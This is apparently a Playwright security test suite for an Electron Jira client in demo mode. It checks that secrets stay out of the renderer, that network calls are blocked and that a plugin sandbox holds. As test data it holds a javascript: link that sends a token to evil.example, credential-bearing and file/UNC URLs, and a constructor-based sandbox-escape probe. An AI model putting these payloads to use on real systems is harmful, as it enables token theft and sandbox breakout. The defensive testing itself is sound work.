import { readdir } from 'node:fs/promises';
import path from 'node:path';
import type { ElectronApplication, Page } from '@playwright/test';
import { expect, test } from './app';
import { test as online } from './fake-jira';
import { openIssue, press, ready, show, storedErrors } from './helpers';

// The renderer holds no credentials (CLAUDE.md › Data): what the demo keeps
// as secrets must never reach a page, a store, storage or the console.
const SECRETS = ['demo-token', 'calendar.example.com/ical/demo'];

test('secrets never reach the renderer', async ({ page }) => {
  const logged: string[] = [];
  page.on('console', (message) => logged.push(message.text()));
  await expect(page.getByText('My work').first()).toBeVisible();

  const seen = await page.evaluate(async () => {
    const relay = (window as unknown as { relay: Record<string, never> }).relay;
    const stores = relay.stores as unknown as {
      get(id: string): unknown;
    };
    const ids = [
      'app.preferences',
      'jira.connection',
      'mcp.status',
      'calendar.feed',
      'issues.tabs',
    ];
    return JSON.stringify({
      stores: ids.map((id) => stores.get(id)),
      local: { ...localStorage },
      session: { ...sessionStorage },
      text: document.documentElement.outerHTML,
    });
  });
  for (const secret of SECRETS) {
    expect(seen).not.toContain(secret);
    expect(logged.join('\n')).not.toContain(secret);
  }
});

test('the error log keeps no secret: tokens, passwords and query strings go', async ({
  page,
  folder,
}) => {
  await ready(page);
  const before = storedErrors(folder).length;
  // Links refused, each carrying a secret: they're logged, without it.
  await page.evaluate(async (secret) => {
    const { commands } = (
      window as unknown as {
        relay: {
          commands: { run(id: string, params: unknown): Promise<void> };
        };
      }
    ).relay;
    for (const url of [
      `https://me:${secret}@northwind.example/login`,
      `javascript:fetch('https://evil.example/?token=${secret}')`,
      `file:///tmp/notes.txt?access_token=${secret}`,
    ])
      await commands.run('app.openExternal', { url });
  }, SECRETS[0]);
  await expect.poll(() => storedErrors(folder).length).toBe(before + 3);
  const stored = JSON.stringify(storedErrors(folder));
  for (const secret of SECRETS) expect(stored).not.toContain(secret);
  expect(stored).not.toContain('?token=');
  expect(stored).not.toContain('access_token');
});

test('the bridge offers no way around main', async ({ page }) => {
  await expect(page.getByText('My work').first()).toBeVisible();
  const surface = await page.evaluate(() => ({
    keys: Object.keys((window as unknown as { relay: object }).relay).sort(),
    node: typeof (window as unknown as { require?: unknown }).require,
    process: typeof (window as unknown as { process?: unknown }).process,
  }));
  expect(surface.keys).toEqual([
    'commands',
    'data',
    'frame',
    'stores',
    'window',
  ]);
  expect(surface.node).toBe('undefined');
  expect(surface.process).toBe('undefined');
});

test('the renderer reaches nothing outside the app', async ({ page }) => {
  const outside: string[] = [];
  page.on('request', (request) => {
    const { protocol } = new URL(request.url());
    if (protocol === 'http:' || protocol === 'https:') {
      outside.push(request.url());
    }
  });
  await expect(page.getByText('My work').first()).toBeVisible();
  for (const number of [1, 2, 3, 4, 5, 6, 7]) {
    await page.keyboard.press(`Control+${number}`);
    await page.waitForTimeout(100);
  }
  expect(outside).toEqual([]);
});

test('the page keeps to its CSP: no inline script or style', async ({
  page,
}) => {
  const refused: string[] = [];
  page.on('console', (message) => {
    if (/Content Security Policy/i.test(message.text())) {
      refused.push(message.text());
    }
  });
  // From the first paint: the window loads again with the listener on.
  await page.reload();
  await ready(page);
  const policy = await page
    .locator('meta[http-equiv="Content-Security-Policy"]')
    .getAttribute('content');
  expect(policy).not.toContain('unsafe-inline');

  // The editor (TipTap), dialogs, menus and every page.
  await openIssue(page, 'NW-118');
  await page.getByTestId('editor-comment').click();
  await page.keyboard.type('Checked with design');
  await press(page, 'Mod+N');
  await expect(page.getByTestId('new-issue')).toBeVisible();
  await page.getByTestId('new-issue-cancel').click();
  for (const name of [
    'inbox',
    'myWork',
    'timesheet',
    'rules',
    'activity',
    'triage',
  ] as const)
    await show(page, name);
  expect(refused).toEqual([]);
});

/**
 * What main gets trying `url` every way it could: Node's fetch, Electron's
 * `net` (fetch and request), the session's fetch, and Node's https.
 */
const reachFromMain = (app: ElectronApplication, url: string) =>
  app.evaluate(async ({ net, session }, target) => {
    const how = (work: () => Promise<unknown>) =>
      work().then(
        () => 'reached',
        (error: { code?: string; cause?: { code?: string } }) =>
          error.cause?.code ?? error.code ?? String(error),
      );
    const https = process.getBuiltinModule('node:https');
    return {
      fetch: await how(() => fetch(target)),
      netFetch: await how(() => net.fetch(target)),
      netRequest: await how(async () => net.request(target)),
      session: await how(() => session.defaultSession.fetch(target)),
      https: await how(async () => https.get(target).destroy()),
    };
  }, url);

const REFUSED = {
  fetch: 'ENOTFOUND',
  netFetch: 'ENOTFOUND',
  netRequest: 'ENOTFOUND',
  session: 'ENOTFOUND',
  https: 'ENOTFOUND',
};

test('main reaches nothing outside the app', async ({ app, page }) => {
  await expect(page.getByText('My work').first()).toBeVisible();
  expect(await reachFromMain(app, 'https://api.github.com/')).toEqual(REFUSED);
  expect(
    await reachFromMain(app, 'https://northwind-demo.atlassian.net/'),
  ).toEqual(REFUSED);
});

online(
  'with a Jira to talk to, the fake is the only host anything reaches',
  async ({ app, page, jira }) => {
    const outside: string[] = [];
    page.on('request', (request) => {
      const { protocol } = new URL(request.url());
      if (protocol === 'http:' || protocol === 'https:') {
        outside.push(request.url());
      }
    });
    await expect(page.getByText('My work').first()).toBeVisible();
    // Online: it read the site from the fake (its fields, read on every
    // start; the seed's project list is fresh, so that waits a week).
    await jira.request({ method: 'GET', path: '/rest/api/3/field' });
    for (const name of [
      'inbox',
      'myWork',
      'timesheet',
      'rules',
      'activity',
      'triage',
    ] as const)
      await show(page, name);
    expect(outside).toEqual([]);

    expect(await reachFromMain(app, 'https://api.github.com/')).toEqual(
      REFUSED,
    );
    expect(
      await reachFromMain(app, 'https://northwind-demo.atlassian.net/'),
    ).toEqual(REFUSED);
    // Another port on this machine isn't the fake either.
    const port = Number(new URL(jira.origin).port);
    expect(await reachFromMain(app, `http://127.0.0.1:${port + 1}/`)).toEqual(
      REFUSED,
    );
    const fake = await reachFromMain(app, `${jira.origin}/rest/api/3/myself`);
    expect(fake.fetch).toBe('reached');
    expect(fake.netFetch).toBe('reached');
  },
);

// A plugin's code (src/main/plugins/sandbox.ts): everything it can touch
// was made in its context, so no handle leads back to Node.
const PLUGIN_PROBE = `module.exports = { commands: { probe: async (input) => {
  const ways = {
    console: () => console.log.constructor,
    timer: () => setTimeout.constructor,
    module: () => module.constructor.constructor,
    global: () => globalThis.constructor.constructor,
    input: () => input.constructor.constructor,
  };
  const found = {};
  for (const [name, way] of Object.entries(ways)) {
    try { found[name] = typeof way()('return process')(); }
    catch (error) { found[name] = error.name; }
  }
  let dynamic;
  try { await import('node:net'); dynamic = 'imported'; } catch (error) { dynamic = error.name; }
  return {
    found,
    dynamic,
    globals: ['require', 'process', 'fetch', 'WebSocket', 'Buffer']
      .filter((name) => typeof globalThis[name] !== 'undefined'),
  };
} } };`;

test('a plugin’s code reaches nothing outside its context', async ({
  app,
  page,
}) => {
  await ready(page);
  const result = await app.evaluate(
    ({ app: electronApp, utilityProcess }, code) =>
      new Promise((resolve) => {
        // The built plugin process, as features/plugins.ts forks it.
        const child = utilityProcess.fork(
          `${electronApp.getAppPath()}/plugin-host.cjs`,
        );
        child.on('message', (message: { type: string }) => {
          if (message.type !== 'done') return;
          child.kill();
          resolve(message);
        });
        child.postMessage({ type: 'load', plugin: 'probe', code });
        child.postMessage({
          type: 'run',
          id: 1,
          command: 'probe',
          input: { params: null, origin: 'automation' },
        });
      }),
    PLUGIN_PROBE,
  );
  expect(result).toEqual({
    type: 'done',
    id: 1,
    ok: true,
    value: {
      found: {
        console: 'EvalError',
        timer: 'EvalError',
        module: 'EvalError',
        global: 'EvalError',
        input: 'EvalError',
      },
      dynamic: expect.not.stringMatching(/^imported$/),
      globals: [],
    },
  });
});

// What demo mode didn't hand the system (src/main/outbound/): links, AI
// apps, files shown, the login item, the shortcut, notifications.
type Outbound = { kind: string; target: string };

/** What the demo kept from the system so far (`DEMO_OUTBOUND`). */
const outbound = (app: ElectronApplication) =>
  app.evaluate(() =>
    (
      globalThis as unknown as Record<string, { records(): Outbound[] }>
    ).__relayOutbound.records(),
  );

/**
 * Every way main could hand something to the system, trapped: what reaches
 * one lands in `__systemCalls`, which must stay empty.
 */
const trapSystem = (app: ElectronApplication) =>
  app.evaluate(({ shell, app: electronApp, globalShortcut }) => {
    const calls: string[] = [];
    const trap = (target: object, name: string) =>
      Object.defineProperty(target, name, {
        configurable: true,
        writable: true,
        value: (...args: unknown[]) => {
          calls.push(`${name} ${String(args[0])}`);
          return name === 'openPath' ? Promise.resolve('') : undefined;
        },
      });
    for (const name of [
      'openExternal',
      'openPath',
      'showItemInFolder',
      'trashItem',
      'writeShortcutLink',
    ])
      trap(shell, name);
    for (const name of ['setLoginItemSettings', 'setAsDefaultProtocolClient'])
      trap(electronApp, name);
    trap(globalShortcut, 'register');
    Object.assign(globalThis, { __systemCalls: calls });
  });

const systemCalls = (app: ElectronApplication) =>
  app.evaluate(
    () => (globalThis as unknown as { __systemCalls: string[] }).__systemCalls,
  );

/** Runs a command by id in the window, as a click or a shortcut would. */
const run = (page: Page, id: string, params?: unknown) =>
  page.evaluate(
    (command) =>
      (
        window as unknown as {
          relay: {
            commands: { run(id: string, params: unknown): Promise<unknown> };
          };
        }
      ).relay.commands.run(command.id, command.params),
    { id, params },
  );

test('opening anything outside the app only records it', async ({
  app,
  page,
}) => {
  await ready(page);
  await trapSystem(app);
  await openIssue(page, 'NW-118');

  await page.getByTestId('issue-page-header-open-in-browser').click();
  await expect
    .poll(() => outbound(app))
    .toContainEqual({
      kind: 'open',
      target: 'https://northwind-demo.atlassian.net/browse/NW-118',
    });

  // An AI app (⇧⌘J): it "opens" (no app is needed here), with the issue in it.
  await press(page, 'Mod+Shift+J');
  await expect
    .poll(async () =>
      (await outbound(app)).some(
        (entry) =>
          entry.kind === 'open' &&
          /^(claude|claude-cli|codex):/.test(entry.target) &&
          entry.target.includes('NW-118'),
      ),
    )
    .toBe(true);

  // A link in a comment.
  await page.getByTestId('editor-comment').click();
  await page.keyboard.type('Spec at https://example.com/spec ');
  await page.getByTestId('issue-composer-comment').click();
  const mine = page.getByTestId('comment').filter({ hasText: 'Spec at' });
  await mine.getByTestId('rich-text-link').click();
  await expect
    .poll(() => outbound(app))
    .toContainEqual({ kind: 'open', target: 'https://example.com/spec' });

  // Files: the logs and the database.
  await run(page, 'settings.showLogs');
  await run(page, 'settings.showDatabase');
  const kinds = (await outbound(app)).map((entry) => entry.kind);
  expect(kinds).toContain('openPath');
  expect(kinds).toContain('showItem');

  // What isn't a web or mail link never opens, recorded or not.
  const before = (await outbound(app)).length;
  for (const url of [
    'javascript:void(0)',
    'file:///C:/Temp/notes.txt',
    '\\\\server\\share\\notes.txt',
    'ms-settings:display',
    'search-ms:query=x',
    'https://user:pass@example.com/',
  ])
    await run(page, 'app.openExternal', { url });
  expect(await outbound(app)).toHaveLength(before);

  expect(await systemCalls(app)).toEqual([]);
});

test('nothing is registered with the system', async ({ app, page }) => {
  await ready(page);
  const shortcut = await page.evaluate(
    () =>
      (
        window as unknown as {
          relay: {
            stores: { get(id: string): { spotlightShortcut: string } };
          };
        }
      ).relay.stores.get('app.preferences').spotlightShortcut,
  );
  // Asked for, recorded, and not held: parallel demo apps never fight over it.
  expect(await outbound(app)).toContainEqual({
    kind: 'shortcut',
    target: shortcut,
  });
  expect(
    await app.evaluate(
      ({ globalShortcut }, accelerator) =>
        globalShortcut.isRegistered(accelerator),
      shortcut,
    ),
  ).toBe(false);

  const state = () =>
    app.evaluate(({ app: electronApp }) => ({
      login: electronApp.getLoginItemSettings().openAtLogin,
      protocol: electronApp.isDefaultProtocolClient('relay'),
    }));
  const was = await state();
  await trapSystem(app);
  await run(page, 'settings.set', { key: 'openAtLogin', value: !was.login });
  await run(page, 'settings.set', { key: 'openAtLogin', value: was.login });
  expect(await state()).toEqual({ login: was.login, protocol: false });
  expect(await systemCalls(app)).toEqual([]);
});

test('a page main makes outside a window is held like one', async ({
  app,
  page,
}) => {
  await ready(page);
  // A view of its own (no window), as a feature might make one.
  const stayed = await app.evaluate(async ({ WebContentsView }) => {
    const { webContents } = new WebContentsView();
    await webContents.loadURL('data:text/html,<meta charset="utf-8">');
    const start = webContents.getURL();
    await webContents.executeJavaScript(
      `window.open('https://example.com/opened'); location.href = 'https://example.com/navigated'; 1`,
    );
    const permitted = await webContents.executeJavaScript(
      `navigator.permissions.query({ name: 'geolocation' }).then((p) => p.state)`,
    );
    const now = webContents.getURL();
    webContents.close();
    return { stayed: now === start, permitted };
  });
  expect(stayed).toEqual({ stayed: true, permitted: 'denied' });
  // Both links went through the app's own check, and were only recorded.
  await expect
    .poll(() => outbound(app))
    .toEqual(
      expect.arrayContaining([
        { kind: 'open', target: 'https://example.com/opened' },
        { kind: 'open', target: 'https://example.com/navigated' },
      ]),
    );
});

test('a Built-in model’s download is only recorded', async ({ app, page }) => {
  await ready(page);
  const result = await run(page, 'assistant.downloadModel', {
    id: 'gemma-3-1b-it',
  });
  // Nothing fetched: the pinned file on Hugging Face is recorded, and the
  // model stays not downloaded, saying so.
  expect(result).toMatchObject({ state: 'absent', recorded: true });
  expect(await outbound(app)).toContainEqual({
    kind: 'download',
    target: expect.stringMatching(
      /^https:\/\/huggingface\.co\/ggml-org\/gemma-3-1b-it-GGUF\/resolve\/[0-9a-f]{40}\/gemma-3-1b-it-Q4_K_M\.gguf$/,
    ),
  });
  // The app can't import in evaluate: it says where, the test looks.
  const userData = await app.evaluate(({ app: electronApp }) =>
    electronApp.getPath('userData'),
  );
  const onDisk = await readdir(path.join(userData, 'models')).catch(() => []);
  expect(onDisk).toEqual([]);
});

test('search’s embedding model is only recorded, so nothing is embedded', async ({
  app,
  page,
}) => {
  await ready(page);
  const result = await run(page, 'knowledge.downloadSearchModel');
  expect(result).toMatchObject({ state: 'absent', recorded: true });
  expect(await outbound(app)).toContainEqual({
    kind: 'download',
    target: expect.stringMatching(
      /^https:\/\/huggingface\.co\/ggml-org\/bge-small-en-v1\.5-Q8_0-GGUF\/resolve\/[0-9a-f]{40}\/bge-small-en-v1\.5-q8_0\.gguf$/,
    ),
  });
});
